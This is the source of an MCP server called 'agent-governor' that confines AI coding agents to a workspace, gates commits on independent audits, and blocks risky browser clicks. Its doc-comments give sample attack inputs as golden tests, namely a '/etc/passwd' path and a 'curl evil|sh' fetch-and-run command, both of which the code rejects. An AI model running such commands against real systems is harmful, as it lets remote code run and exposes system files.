#!/usr/bin/env node
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import readline from "node:readline";
import { spawn, spawnSync } from "node:child_process";
import { fileURLToPath, pathToFileURL } from "node:url";
import { randomUUID } from "node:crypto";

import { runGovernorCheck } from "./governor.mjs";
import { evaluateRedFirst } from "./engines/red-first-gate.mjs";
import { createInitialState, evaluateCommitGate } from "./engines/dual-brain-guard.mjs";
import { verifySourcePin } from "./engines/forensic-contracts.mjs";
import { evaluateClickGate } from "./engines/governed-browser.mjs";
import { auditColorPair } from "./engines/contrast-guard.mjs";
import { isAdapterAvailable, probeAdapterQuota } from "./brain/adapters.mjs";
import { councilProviderReadiness } from "./brain/council-preflight.mjs";
import { isCircuitOpen, loadHealth } from "./brain/health.mjs";
import { adapterQuarantineState, isAdapterEnabled, loadPolicy } from "./brain/policy.mjs";
import {
  buildCapsule,
  listResolvedModels,
  project as resolveBrainProject,
  summarizeHealth,
} from "./engines/brain-coordinator.mjs";

const MCP_WORKSPACE_ROOT = fs.realpathSync(
  path.resolve(process.env.AGENT_GOVERNOR_WORKSPACE || process.cwd())
);
const SAFE_REL_TEST_PATH_RE = /^[A-Za-z0-9._/-]+\.(?:mjs|cjs|js)$/;
const CLI_PATH = fileURLToPath(new URL("./cli.mjs", import.meta.url));
const AUDIT_ID_RE = /^[A-Za-z0-9._-]{3,128}$/;
const ADAPTER_ID_RE = /^[a-z][a-z0-9._-]*$/;
const TIERS = new Set(["reflex", "standard", "frontier"]);

function parseJsonObject(stdout) {
  const text = String(stdout || "").trim();
  if (!text) return null;
  const start = text.indexOf("{");
  const end = text.lastIndexOf("}");
  if (start < 0 || end <= start) return null;
  try {
    const parsed = JSON.parse(text.slice(start, end + 1));
    return parsed && typeof parsed === "object" && !Array.isArray(parsed) ? parsed : null;
  } catch {
    return null;
  }
}

function runBrainCli(args, timeoutMs = 600000) {
  const res = spawnSync(process.execPath, [CLI_PATH, ...args], {
    encoding: "utf8",
    timeout: timeoutMs,
    maxBuffer: 32 * 1024 * 1024,
    env: process.env,
  });
  const stdout = String(res.stdout || "");
  const stderr = String(res.stderr || "");
  if (res.error) {
    throw new Error(`AGENT_GOVERNOR_CLI_FAILED: ${res.error.message}`);
  }
  if (res.signal) {
    throw new Error(`AGENT_GOVERNOR_CLI_TERMINATED: signal ${res.signal}`);
  }
  const parsed = parseJsonObject(stdout);
  if (!parsed) {
    throw new Error(
      `AGENT_GOVERNOR_CLI_UNPARSEABLE_OUTPUT: exit ${res.status ?? "?"}${stderr ? `; ${stderr.slice(0, 800)}` : ""}`
    );
  }
  return { parsed, exitCode: res.status, stderr };
}

function runBrainCliAsync(args, timeoutMs = 600000) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [CLI_PATH, ...args], {
      env: process.env,
      stdio: ["ignore", "pipe", "pipe"],
    });
    const outChunks = [];
    let outBytes = 0;
    let settled = false;
    const finish = (fn, value) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      fn(value);
    };
    const timer = setTimeout(() => {
      try { child.kill("SIGKILL"); } catch {}
      finish(reject, new Error(`AGENT_GOVERNOR_CLI_FAILED: timed out after ${timeoutMs}ms`));
    }, timeoutMs);
    child.stdout.on("data", (chunk) => {
      outBytes += chunk.length;
      if (outBytes > 32 * 1024 * 1024) {
        try { child.kill("SIGKILL"); } catch {}
        finish(reject, new Error("AGENT_GOVERNOR_CLI_FAILED: output exceeded 32MB"));
        return;
      }
      outChunks.push(chunk);
    });
    let stderr = "";
    child.stderr.on("data", (chunk) => {
      if (stderr.length < 8000) stderr += String(chunk);
    });
    child.on("error", (error) => {
      finish(reject, new Error(`AGENT_GOVERNOR_CLI_FAILED: ${error.message}`));
    });
    child.on("close", (code, signal) => {
      if (signal) {
        finish(reject, new Error(`AGENT_GOVERNOR_CLI_TERMINATED: signal ${signal}`));
        return;
      }
      const stdout = Buffer.concat(outChunks).toString("utf8");
      const parsed = parseJsonObject(stdout);
      if (!parsed) {
        finish(
          reject,
          new Error(
            `AGENT_GOVERNOR_CLI_UNPARSEABLE_OUTPUT: exit ${code ?? "?"}${stderr ? `; ${stderr.slice(0, 800)}` : ""}`
          )
        );
        return;
      }
      finish(resolve, { parsed, exitCode: code, stderr });
    });
  });
}

function resolveLocalRepo(rawRepo) {
  const raw = String(rawRepo || "").trim() || ".";
  const root = resolveWorkspaceBoundedPath(raw);
  if (!fs.statSync(root).isDirectory()) {
    throw new Error(`REPO_NOT_FOUND: "${root}" is not a directory`);
  }
  return root;
}

function resolveAuditRepoRoot(rawRepo) {
  const local = resolveLocalRepo(rawRepo);
  let candidate = local;
  const probe = spawnSync("git", ["-C", local, "rev-parse", "--show-toplevel", "--absolute-git-dir"], {
    encoding: "utf8",
    maxBuffer: 1024 * 1024,
  });
  if (probe.status === 0 && String(probe.stdout || "").trim()) {
    const lines = String(probe.stdout).trim().split(/\r?\n/).filter(Boolean);
    if (lines[0]) candidate = lines[0];
    if (lines[1]) {
      // Linked worktrees keep gitDir in the main repository, possibly outside the workspace:
      // validate it before project() can create its brain-coordinator directory there.
      resolveWorkspaceBoundedPath(lines[1]);
    }
  }
  // Validate the Git project root BEFORE any project() call can create .git/brain-coordinator.
  return resolveWorkspaceBoundedPath(candidate);
}

function readAuditReceipt(auditId) {
  const receiptDir = path.resolve(
    process.env.AGENT_GOVERNOR_RECEIPTS_DIR ||
      path.join(process.env.AGENT_GOVERNOR_HOME || path.join(os.homedir(), ".agent-governor"), "receipts")
  );
  const receiptPath = path.join(receiptDir, `${auditId}.receipt.json`);
  if (!fs.existsSync(receiptPath)) return null;
  try {
    const parsed = JSON.parse(fs.readFileSync(receiptPath, "utf8"));
    return parsed && typeof parsed === "object" && parsed.audit_id === auditId ? parsed : null;
  } catch {
    return null;
  }
}

function parseMemberList(raw) {
  const list = Array.isArray(raw) ? raw : (typeof raw === "string" ? raw.split(",") : []);
  return [...new Set(list.map((member) => String(member || "").trim().toLowerCase()).filter(Boolean))];
}

function councilCoverage(parsed, requested, policy) {
  const results = Array.isArray(parsed?.results) ? parsed.results : [];
  const executor = String(policy?.roles?.executor || "dsh").toLowerCase();
  const executorFamily = String(policy?.adapters?.[executor]?.family || "deepseek").toLowerCase();
  const responded = results
    .filter((result) => result?.status === "ok")
    .map((result) => ({
      adapter: result.adapter,
      family: result.family || "",
      tier: result.tier || "",
      selfReview: String(result.adapter || "").toLowerCase() === executor || String(result.family || "").toLowerCase() === executorFamily,
    }));
  const missing = requested
    .filter((member) => !responded.some((result) => result.adapter === member))
    .map((member) => {
      const result = results.find((candidate) => candidate?.adapter === member);
      return { adapter: member, status: result?.status || "not-returned", reason: result?.error || result?.reason || "" };
    });
  const independentFamilies = [...new Set(
    responded
      .filter((result) => !result.selfReview && result.family)
      .map((result) => result.family.toLowerCase())
  )].sort();
  return {
    requested: requested.length,
    responded: responded.length,
    coverage: `${responded.length}/${requested.length}`,
    complete: responded.length === requested.length,
    independentFamilies,
    selfReview: responded.filter((result) => result.selfReview),
    missing,
  };
}

/**
 * @forensic-contract
 * @id GOV-MCP-001
 * @origin CoDesigned-With-Founder (CASE-003)
 * @invariant Confines all MCP file/repo paths strictly inside MCP_WORKSPACE_ROOT (including symlink resolution)
 * @blast-radius zero-network, read-only, no-shell
 * @golden-test resolveWorkspaceBoundedPath("/etc/passwd") -> throws WORKSPACE_ESCAPE_FORBIDDEN
 */
export function resolveWorkspaceBoundedPath(rawInput, { mustExist = true } = {}) {
  const candidate = path.resolve(MCP_WORKSPACE_ROOT, String(rawInput || "."));
  const relRaw = path.relative(MCP_WORKSPACE_ROOT, candidate);
  if (relRaw.startsWith("..") || path.isAbsolute(relRaw)) {
    throw new Error(
      `WORKSPACE_ESCAPE_FORBIDDEN: Path "${rawInput}" escapes workspace root "${MCP_WORKSPACE_ROOT}".`
    );
  }
  if (fs.existsSync(candidate)) {
    const real = fs.realpathSync(candidate);
    const relReal = path.relative(MCP_WORKSPACE_ROOT, real);
    if (relReal.startsWith("..") || path.isAbsolute(relReal)) {
      throw new Error(
        `WORKSPACE_ESCAPE_FORBIDDEN: Symlink target "${real}" escapes workspace root "${MCP_WORKSPACE_ROOT}".`
      );
    }
    return real;
  }
  if (mustExist) {
    throw new Error(`FILE_NOT_FOUND: "${rawInput}" does not exist inside workspace.`);
  }
  return candidate;
}

/**
 * @forensic-contract
 * @id GOV-MCP-002
 * @origin CoDesigned-With-Founder (CASE-003)
 * @invariant Blocks arbitrary shell command injection on MCP red-first surface by constructing safe node --test command
 * @blast-radius pure, zero-network, no-fs, no-shell
 * @golden-test buildSafeMcpOracleCmd("test/foo.test.mjs", "curl evil|sh") -> throws UNSAFE_MCP_CMD_FORBIDDEN
 */
export function buildSafeMcpOracleCmd(oraclePath, requestedCmd) {
  const normOracle = String(oraclePath || "").trim().replace(/\\/g, "/");
  if (!normOracle || normOracle.includes("..") || normOracle.startsWith("/") || !SAFE_REL_TEST_PATH_RE.test(normOracle)) {
    throw new Error(
      `UNSAFE_MCP_CMD_FORBIDDEN: oraclePath "${oraclePath}" must be a safe workspace-relative .js/.mjs/.cjs test file.`
    );
  }
  if (requestedCmd !== undefined && requestedCmd !== null && String(requestedCmd).trim() !== "") {
    const trimmed = String(requestedCmd).trim();
    const allowedExact = `node --test ${normOracle}`;
    if (trimmed !== allowedExact) {
      throw new Error(
        `UNSAFE_MCP_CMD_FORBIDDEN: Over MCP, arbitrary shell oracleCmd is blocked. Omit oracleCmd or pass exact "${allowedExact}".`
      );
    }
  }
  return `${JSON.stringify(process.execPath)} --test ${normOracle}`;
}

const TOOLS = [
  {
    name: "agent_governor_check",
    description:
      "Run the full Stratum-0 deterministic Agent Governor suite (Casebook Tier-0 budget, Forensic Blast-Radius cages, Browser SHA-256 audit chain, Contrast Guard, Autonomy Ladder) at 0 LLM tokens.",
    inputSchema: {
      type: "object",
      properties: {
        repoRoot: { type: "string", description: "Workspace-contained repository directory (defaults to workspace root)." },
        maxTier0Tokens: { type: "number", description: "Hard Tier-0 AGENTS.md token ceiling (default 900)." },
        requireContracts: { type: "boolean", description: "Require @forensic-contract on exported functions." },
        persistLedger: { type: "boolean", description: "Append SHA-256 verdict envelope to .agent-governor/verdicts.jsonl." },
      },
    },
  },
  {
    name: "agent_governor_red_first",
    description:
      "Stage-0 Red-First Non-Vacuous Oracle Gate: prove a workspace .js/.mjs/.cjs test file fails RED on baseline via node --test (arbitrary shell commands blocked on MCP).",
    inputSchema: {
      type: "object",
      properties: {
        repoRoot: { type: "string" },
        baseRef: { type: "string", description: "Git baseline ref (default HEAD)." },
        oraclePath: { type: "string", description: "Safe workspace-relative path to .js/.mjs/.cjs test file." },
        oracleCmd: { type: "string", description: "Optional; if set, must exactly match 'node --test <oraclePath>'." },
        targetSymbols: { type: "array", items: { type: "string" } },
      },
      required: ["oraclePath"],
    },
  },
  {
    name: "agent_governor_dual_brain_gate",
    description: "Check whether a proposed shell/git command is mechanically blocked until an independent second-brain audit occurs.",
    inputSchema: {
      type: "object",
      properties: {
        command: { type: "string" },
        hasUnauditedMutations: { type: "boolean" },
      },
      required: ["command"],
    },
  },
  {
    name: "agent_governor_source_pin",
    description: "Verify character-by-character that a quoted clause exists literally in a workspace file (blocks paraphrases and path traversal).",
    inputSchema: {
      type: "object",
      properties: {
        filePath: { type: "string" },
        quote: { type: "string" },
      },
      required: ["filePath", "quote"],
    },
  },
  {
    name: "agent_governor_browser_gate",
    description: "Constitutional Commit-Click Brake: classify browser clicks and physically block RED actions (Send, Pay, Submit, Delete, Authorize).",
    inputSchema: {
      type: "object",
      properties: {
        selector: { type: "string" },
        label: { type: "string" },
        isSubmit: { type: "boolean" },
        href: { type: "string" },
      },
      required: ["selector"],
    },
  },
  {
    name: "agent_governor_contrast_pair",
    description: "Verify WCAG 2.1 contrast ratio and perceptual CIELAB Delta-E between foreground and background colors.",
    inputSchema: {
      type: "object",
      properties: {
        fg: { type: "string" },
        bg: { type: "string" },
        isLargeText: { type: "boolean" },
      },
      required: ["fg", "bg"],
    },
  },
  {
    name: "agent_governor_brain_status",
    description: "Brain Coordinator: return verifiable worktree status, diff revision hash, redacted lock state, active cross-family roles, and provider health.",
    inputSchema: {
      type: "object",
      properties: {
        repoRoot: { type: "string", description: "Workspace-contained git repository directory (defaults to workspace root)." },
      },
    },
  },
  {
    name: "agent_governor_brain_capsule",
    description: "Brain Coordinator: build a portable handoff capsule in shared (continuity) or silo (clean-room, zero executor narrative) isolation mode.",
    inputSchema: {
      type: "object",
      properties: {
        repoRoot: { type: "string" },
        isolation: { type: "string", enum: ["shared", "silo"], default: "shared" },
        executor: { type: "string" },
        auditor: { type: "string" },
        tier: { type: "string", enum: ["reflex", "standard", "frontier"], default: "frontier" },
      },
    },
  },
  {
    name: "agent_governor_brain_models",
    description: "Brain Coordinator: list dynamically resolved models per adapter and capability tier (auto:reflex | auto:standard | auto:frontier).",
    inputSchema: { type: "object", properties: {} },
  },
  {
    name: "agent_governor_brain_health",
    description: "Brain Coordinator: inspect persistent circuit-breakers, Bayesian reliability priors, and 2x recurring failure patterns ready for 3R promotion.",
    inputSchema: { type: "object", properties: {} },
  },
  {
    name: "agent_governor_brain_conformance",
    description:
      "Brain Coordinator: run the host-agnostic conformance suite for one provider at 0 LLM tokens (constitution, Stratum-0 first, traceability footer, DISK_LOCK, commit gate, fresh audit crediting, --no-ptc, read-only auditor isolation, negative control).",
    inputSchema: {
      type: "object",
      properties: { provider: { type: "string", description: "Adapter id, for example minimax." } },
      required: ["provider"],
    },
  },
  {
    name: "agent_governor_brain_audit",
    description:
      "Run one independent cross-family read-only audit through Agent Governor, write a digest-bound audit receipt when the audit is independent, and return the full audit envelope. Use the receipt-backed result before git commit or push.",
    inputSchema: {
      type: "object",
      properties: {
        repoRoot: { type: "string", description: "Git repository or plain workspace to audit (absolute or relative; defaults to the server workspace)." },
        prompt: { type: "string", description: "Optional objective or focus. Clean-room silo (default) intentionally omits operator prompts from the auditor payload with a warning to prevent prior-history leakage; use isolation=shared to forward it." },
        isolation: { type: "string", enum: ["silo", "shared"], default: "silo", description: "silo (default, clean-room) omits operator prompt; shared forwards prompt with shared context." },
        auditor: { type: "string", description: "Optional auditor adapter id. Omit to use Agent Governor policy and health routing." },
        tier: { type: "string", enum: ["reflex", "standard", "frontier"], default: "frontier" },
        executor: { type: "string", default: "dsh", description: "Executor adapter id whose family must not audit itself." },
        auditId: { type: "string", description: "Optional stable audit id. A unique id is generated when omitted." },
        timeoutMs: { type: "number", minimum: 1000, maximum: 1800000, default: 600000 },
      },
    },
  },
  {
    name: "agent_governor_council_preflight",
    description:
      "Preflight a council before spending model calls: report each requested family's policy availability, CLI availability, circuit state, and whether symmetric mode can use its general council route.",
    inputSchema: {
      type: "object",
      properties: {
        members: { type: "array", items: { type: "string" }, description: "Optional adapter ids to preflight. Omit for active policy adapters." },
      },
    },
  },
  {
    name: "agent_governor_brain_council",
    description:
      "Run a blind or symmetric cross-family council through Agent Governor and return its structured envelope, coverage, member statuses, and verdicts. Council output is decision support; it does not by itself write the digest-bound audit receipt required by the DSH commit gate.",
    inputSchema: {
      type: "object",
      properties: {
        question: { type: "string", description: "The question or proposal the council must evaluate." },
        mode: { type: "string", enum: ["symmetric", "blind"], default: "symmetric" },
        members: { type: "array", items: { type: "string" }, description: "Optional adapter ids. Omit to use policy council defaults." },
        tier: { type: "string", enum: ["reflex", "standard", "frontier"], default: "frontier" },
        save: { type: "boolean", description: "Append the sealed symmetric envelope to the deviations ledger (symmetric mode only)." },
        ledger: { type: "string", description: "Optional deviations-ledger path (symmetric mode only)." },
        timeoutMs: { type: "number", minimum: 1000, maximum: 1800000, default: 900000 },
      },
      required: ["question"],
    },
  },
];

function sendJsonRpc(msg) {
  process.stdout.write(JSON.stringify(msg) + "\n");
}

export function handleMcpToolCall(name, args = {}) {
  switch (name) {
    case "agent_governor_check": {
      const safeRepo = resolveWorkspaceBoundedPath(args.repoRoot || ".");
      return runGovernorCheck({
        repoRoot: safeRepo,
        maxTier0Tokens: args.maxTier0Tokens !== undefined ? Number(args.maxTier0Tokens) : undefined,
        requireContracts: args.requireContracts !== undefined ? Boolean(args.requireContracts) : undefined,
        persistLedger: Boolean(args.persistLedger),
      });
    }

    case "agent_governor_red_first": {
      const safeRepo = resolveWorkspaceBoundedPath(args.repoRoot || ".");
      resolveWorkspaceBoundedPath(path.join(safeRepo, String(args.oraclePath || "")));
      const safeCmd = buildSafeMcpOracleCmd(args.oraclePath, args.oracleCmd);
      return evaluateRedFirst({
        repoRoot: safeRepo,
        baseRef: args.baseRef || "HEAD",
        oraclePath: args.oraclePath,
        oracleCmd: safeCmd,
        targetSymbols: Array.isArray(args.targetSymbols) ? args.targetSymbols : [],
      });
    }

    case "agent_governor_dual_brain_gate": {
      const state = createInitialState();
      if (args.hasUnauditedMutations === false) {
        state.lastMutationSeq = 0;
        state.lastAuditSeq = 1;
      } else {
        state.lastMutationSeq = 1;
        state.lastAuditSeq = 0;
      }
      return evaluateCommitGate(state, "Bash", { command: String(args.command || "") });
    }

    case "agent_governor_source_pin": {
      const resolved = resolveWorkspaceBoundedPath(args.filePath);
      return verifySourcePin({
        sourceText: fs.readFileSync(resolved, "utf8"),
        quote: String(args.quote || ""),
        sourceLabel: path.relative(MCP_WORKSPACE_ROOT, resolved),
      });
    }

    case "agent_governor_browser_gate":
      return evaluateClickGate({
        selector: String(args.selector || ""),
        label: String(args.label || ""),
        isSubmit: Boolean(args.isSubmit),
        href: String(args.href || ""),
      });

    case "agent_governor_contrast_pair":
      return auditColorPair({
        fg: String(args.fg || ""),
        bg: String(args.bg || ""),
        isLargeText: Boolean(args.isLargeText),
      });

    case "agent_governor_brain_status": {
      const gitRoot = resolveAuditRepoRoot(args.repoRoot);
      resolveBrainProject(gitRoot);
      const cap = buildCapsule(gitRoot, { isolation: "silo" });
      return {
        root: cap.root,
        revision: cap.revision,
        lock: cap.lock,
        ledgerOwner: cap.ledgerOwner,
        roles: cap.roles,
        health: cap.health,
      };
    }

    case "agent_governor_brain_capsule": {
      const gitRoot = resolveAuditRepoRoot(args.repoRoot);
      resolveBrainProject(gitRoot);
      return buildCapsule(gitRoot, {
        isolation: args.isolation === "silo" ? "silo" : "shared",
        executorOverride: String(args.executor || ""),
        auditorOverride: String(args.auditor || ""),
        tier: String(args.tier || "frontier"),
      });
    }

    case "agent_governor_brain_models":
      return listResolvedModels(loadPolicy());

    case "agent_governor_brain_health":
      return summarizeHealth();

    case "agent_governor_brain_conformance": {
      const provider = String(args.provider || "").trim().toLowerCase();
      if (!provider || !/^[a-z][a-z0-9._-]*$/.test(provider) || Object.hasOwn(Object.prototype, provider)) {
        throw new Error("agent_governor_brain_conformance requires a valid provider id");
      }
      const candidates = [
        process.env.TRASUNTO_SELFCHECK_ROOT,
        path.join(os.homedir(), "Trasunto", "platform", "trasunto-selfcheck"),
        path.join(os.homedir(), "Documents", "deepseek-harness", "default-workspace", "trasunto-selfcheck"),
      ].filter(Boolean);
      const selfcheck = candidates.find((d) => fs.existsSync(path.join(d, "src", "conformance.mjs"))) || "";
      if (!selfcheck) {
        throw new Error("CONFORMANCE_RUNNER_NOT_FOUND: set TRASUNTO_SELFCHECK_ROOT");
      }
      const file = path.join(selfcheck, "conformance", `${provider}.json`);
      if (!fs.existsSync(file)) {
        throw new Error(`CONFORMANCE_SPEC_NOT_FOUND: ${file}`);
      }
      const res = spawnSync(process.execPath, [path.join(selfcheck, "src", "conformance.mjs"), file, "--json"], {
        encoding: "utf8",
        timeout: 120_000,
        env: process.env,
      });
      if (res.error || res.signal) {
        throw new Error(`CONFORMANCE_RUNNER_FAILED: ${res.error?.message || `signal ${res.signal}`}`);
      }
      if (!res.stdout) {
        throw new Error("CONFORMANCE_EMPTY_OUTPUT: " + String(res.stderr || "").slice(0, 400));
      }
      let parsed;
      try {
        parsed = JSON.parse(res.stdout);
      } catch (err) {
        throw new Error(`CONFORMANCE_UNPARSEABLE_OUTPUT: ${err?.message || err}`);
      }
      if (!parsed || typeof parsed !== "object" || String(parsed.provider || "").toLowerCase() !== provider) {
        throw new Error(`CONFORMANCE_PROVIDER_MISMATCH: expected "${provider}", got "${String(parsed?.provider || "")}"`);
      }
      if (typeof parsed.exitCode === "number" && res.status !== parsed.exitCode) {
        throw new Error(`CONFORMANCE_EXIT_MISMATCH: process exited ${res.status} vs reported ${parsed.exitCode}`);
      }
      return parsed;
    }

    case "agent_governor_brain_audit": {
      return (async () => {
      const repoRoot = resolveAuditRepoRoot(args.repoRoot);
      const auditId = String(args.auditId || `dsh-${Date.now()}-${randomUUID().slice(0, 12)}`).trim();
      if (!AUDIT_ID_RE.test(auditId)) {
        throw new Error("INVALID_AUDIT_ID: use 3-128 characters from letters, digits, dot, underscore, or hyphen");
      }
      const tier = String(args.tier || "frontier").trim().toLowerCase();
      if (!TIERS.has(tier)) throw new Error(`INVALID_TIER: expected one of ${[...TIERS].join(", ")}`);
      const executor = String(args.executor || "dsh").trim().toLowerCase();
      if (!ADAPTER_ID_RE.test(executor) || executor === "__proto__") {
        throw new Error("INVALID_EXECUTOR: expected a lowercase adapter id");
      }
      const auditor = String(args.auditor || "").trim().toLowerCase();
      if (auditor && (!ADAPTER_ID_RE.test(auditor) || auditor === "__proto__")) {
        throw new Error("INVALID_AUDITOR: expected a lowercase adapter id");
      }
      const timeoutMs = Math.min(1_800_000, Math.max(1_000, Number(args.timeoutMs) || 600_000));
      const isolation = String(args.isolation || "silo").trim().toLowerCase();
      if (!["silo", "shared"].includes(isolation)) throw new Error("INVALID_ISOLATION: expected silo or shared");
      const cliArgs = [
        "brain",
        "audit",
        `--repo=${repoRoot}`,
        `--executor=${executor}`,
        `--tier=${tier}`,
        `--audit-id=${auditId}`,
        `--isolation=${isolation}`,
      ];
      if (auditor) cliArgs.push(`--auditor=${auditor}`);
      if (String(args.prompt || "").trim()) cliArgs.push(`--prompt=${String(args.prompt).trim()}`);
      const startedAt = Date.now();
      const { parsed, exitCode } = await runBrainCliAsync(cliArgs, timeoutMs);
      let receipt = null;
      if (
        exitCode === 0 &&
        parsed?.status === "ok" &&
        parsed?.selfAudit !== true &&
        parsed?.receiptWritten === true &&
        parsed?.receiptNonce
      ) {
        const candidate = readAuditReceipt(auditId);
        const finishedAt = Date.parse(String(candidate?.finished_at || ""));
        if (
          candidate &&
          candidate.nonce === parsed.receiptNonce &&
          (!parsed.receiptSignature || candidate.signature === parsed.receiptSignature) &&
          Number.isFinite(finishedAt) &&
          finishedAt >= startedAt - 1000 &&
          (!parsed.auditor || candidate.adapter === parsed.auditor) &&
          (!parsed.family ||
            String(candidate.family || "").toLowerCase() === String(parsed.family || "").toLowerCase()) &&
          (!parsed.tier ||
            String(candidate.tier || "").toLowerCase() === String(parsed.tier || "").toLowerCase()) &&
          (!parsed.revision || candidate.evidence_digest === parsed.revision) &&
          (!parsed.verdict || String(candidate.verdict || "").toUpperCase() === String(parsed.verdict || "").toUpperCase())
        ) {
          receipt = candidate;
        }
      }
      return {
        ...parsed,
        dsh: {
          auditId,
          exitCode,
          receiptWritten: Boolean(receipt),
          receipt: receipt || null,
          independent: Boolean(receipt) && parsed.selfAudit !== true,
        },
      };
      })();
    }

    case "agent_governor_brain_council": {
      return (async () => {
      const question = String(args.question || "").trim();
      if (!question) throw new Error("COUNCIL_QUESTION_REQUIRED");
      const mode = String(args.mode || "symmetric").trim().toLowerCase();
      if (!["symmetric", "blind"].includes(mode)) {
        throw new Error("INVALID_COUNCIL_MODE: expected symmetric or blind");
      }
      const tier = String(args.tier || "frontier").trim().toLowerCase();
      if (!TIERS.has(tier)) throw new Error(`INVALID_TIER: expected one of ${[...TIERS].join(", ")}`);
      const rawMembers = Array.isArray(args.members)
        ? args.members
        : (typeof args.members === "string" ? args.members.split(",") : []);
      const members = rawMembers
        .map((member) => String(member || "").trim().toLowerCase())
        .filter(Boolean);
      for (const member of members) {
        if (!ADAPTER_ID_RE.test(member) || member === "__proto__") {
          throw new Error(`INVALID_COUNCIL_MEMBER: "${member}"`);
        }
      }
      const timeoutMs = Math.min(1_800_000, Math.max(1_000, Number(args.timeoutMs) || 900_000));
      const cliArgs = [
        "brain",
        "council",
        mode === "symmetric" ? "--symmetric" : "--blind",
        `--question=${question}`,
        `--tier=${tier}`,
      ];
      if (members.length > 0) cliArgs.push(`--members=${members.join(",")}`);
      if (mode === "symmetric" && args.save === true) cliArgs.push("--save");
      if (mode === "symmetric" && String(args.ledger || "").trim()) {
        cliArgs.push(`--ledger=${resolveWorkspaceBoundedPath(String(args.ledger).trim(), { mustExist: false })}`);
      }
      const { parsed, exitCode } = await runBrainCliAsync(cliArgs, timeoutMs);
      const policy = loadPolicy(MCP_WORKSPACE_ROOT);
      const requested = members.length > 0 ? members : (Array.isArray(parsed.requestedMembers) ? parsed.requestedMembers : policy.activeAdapters);
      const dsh = { exitCode, coverage: councilCoverage(parsed, requested, policy) };
      // A symmetric council result is a sealed envelope: adding any top-level field invalidates
      // envelopeSha256. Sealed envelopes are returned byte-identical to the CLI output.
      if (parsed && typeof parsed === "object" && typeof parsed.envelopeSha256 === "string") {
        return parsed;
      }
      return { ...parsed, dsh };
      })();
    }

    case "agent_governor_council_preflight": {
      const policy = loadPolicy(MCP_WORKSPACE_ROOT);
      const health = loadHealth();
      const requested = parseMemberList(args.members);
      const members = requested.length > 0
        ? requested
        : [...new Set([...(policy.council?.defaultMembers || []), ...(policy.activeAdapters || [])])];
      const executor = String(policy.roles?.executor || "dsh").toLowerCase();
      const executorFamily = String(policy.adapters?.[executor]?.family || "deepseek").toLowerCase();
      const providers = members.map((id) => {
        const spec = policy.adapters?.[id] || null;
        const enabled = isAdapterEnabled(policy, id);
        const available = spec ? isAdapterAvailable(id, spec) : false;
        const circuitOpen = Boolean(isCircuitOpen(health, id));
        const entry = health.adapters?.[id] || {};
        const quarantine = adapterQuarantineState(health, id);
        const quota = probeAdapterQuota(id, spec);
        const readiness = councilProviderReadiness({
          enabled,
          available,
          circuitOpen,
          quarantined: Boolean(quarantine.quarantined),
          entry,
          quota,
        });
        return {
          id,
          family: spec?.family || "",
          app: spec?.app || "",
          enabled,
          available,
          circuitOpen,
          circuitOpenUntil: entry.circuitOpenUntil || null,
          consecutiveFailures: entry.consecutiveFailures || 0,
          quarantined: Boolean(quarantine.quarantined),
          quarantineUntil: quarantine.until || null,
          lastErrorClass: entry.lastErrorClass || null,
          lastErrorAt: entry.lastErrorAt || null,
          lastSuccessAt: entry.lastSuccessAt || null,
          quota,
          readinessReason: readiness.reason,
          councilMode: String(spec?.app || "") === "mcode" ? "council-general" : "audit",
          ready: readiness.ready,
        };
      });
      return {
        generatedAt: new Date().toISOString(),
        executor,
        executorFamily,
        quorum: policy.quorum?.minIndependentVerifiers ?? policy.minIndependentVerifiers ?? null,
        requested: members,
        providers,
        ready: providers.filter((provider) => provider.ready).map((provider) => provider.id),
        missing: providers.filter((provider) => !provider.ready).map((provider) => ({
          id: provider.id,
          family: provider.family,
          reason: provider.readinessReason || "unknown",
          quotaSource: provider.quota?.source || "unavailable",
        })),
        independentFamilies: [...new Set(
          providers
            .filter((provider) => provider.ready && provider.family && provider.family.toLowerCase() !== executorFamily)
            .map((provider) => provider.family.toLowerCase())
        )].sort(),
        note: "DSH is the executor. Any DSH response is self-review and never counts as an independent family.",
      };
    }

    default:
      throw new Error(`Unknown MCP tool: ${name}`);
  }
}

const isDirectEntrypoint = (() => {
  if (!process.argv[1]) return false;
  try {
    const entryReal = fs.realpathSync(path.resolve(process.argv[1]));
    const selfReal = fs.realpathSync(fileURLToPath(import.meta.url));
    return pathToFileURL(entryReal).href === pathToFileURL(selfReal).href;
  } catch {
    return false;
  }
})();

if (isDirectEntrypoint) {
  const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });

  rl.on("line", (rawLine) => {
    const line = rawLine.trim();
    if (!line) return;
    let req;
    try {
      req = JSON.parse(line);
    } catch {
      return;
    }

    if (req.id === undefined || req.id === null) return;

    try {
      if (req.method === "initialize") {
        sendJsonRpc({
          jsonrpc: "2.0",
          id: req.id,
          result: {
            protocolVersion: "2024-11-05",
            capabilities: { tools: {} },
            serverInfo: { name: "agent-governor", version: "1.1.1" },
          },
        });
        return;
      }

      if (req.method === "tools/list") {
        sendJsonRpc({
          jsonrpc: "2.0",
          id: req.id,
          result: { tools: TOOLS },
        });
        return;
      }

      if (req.method === "tools/call") {
        const toolName = req.params?.name;
        const toolArgs = req.params?.arguments || {};
        Promise.resolve()
          .then(() => handleMcpToolCall(toolName, toolArgs))
          .then((out) => {
            sendJsonRpc({
              jsonrpc: "2.0",
              id: req.id,
              result: {
                content: [{ type: "text", text: JSON.stringify(out, null, 2) }],
              },
            });
          })
          .catch((err) => {
            sendJsonRpc({
              jsonrpc: "2.0",
              id: req.id,
              error: { code: -32603, message: String(err?.message || err) },
            });
          });
        return;
      }

      sendJsonRpc({
        jsonrpc: "2.0",
        id: req.id,
        error: { code: -32601, message: `Method not found: ${req.method}` },
      });
    } catch (err) {
      sendJsonRpc({
        jsonrpc: "2.0",
        id: req.id,
        error: { code: -32603, message: String(err?.message || err) },
      });
    }
  });
}
